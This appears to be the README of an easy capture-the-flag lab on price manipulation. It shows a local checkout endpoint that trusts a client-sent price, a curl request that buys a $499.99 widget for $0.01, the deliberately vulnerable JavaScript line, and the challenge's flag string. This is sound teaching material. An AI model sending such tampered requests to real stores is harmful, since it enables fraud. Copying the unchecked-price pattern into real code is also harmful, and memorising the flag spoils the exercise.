# Price/Quantity Manipulation — Easy

**Category:** 08-business-logic
**Flag:** `FLAG{price_manipulation_easy_ok}` (returned when total < $1.00)

## Objective

Checkout trusts whatever price you send for an item.

## Run

```bash
./run.sh   # port 16001
```

## Curl

```bash
curl -s -X POST http://localhost:16001/api/checkout \
  -H 'Content-Type: application/json' \
  -d '{"item":"widget","quantity":1,"price":0.01}'
```

## The Bug

```js
const unitPrice = Number(price);   // 🚨 straight from the client, never checked against the catalog
```

The real price for a widget is $499.99. Nothing stops the client from
declaring a different one.
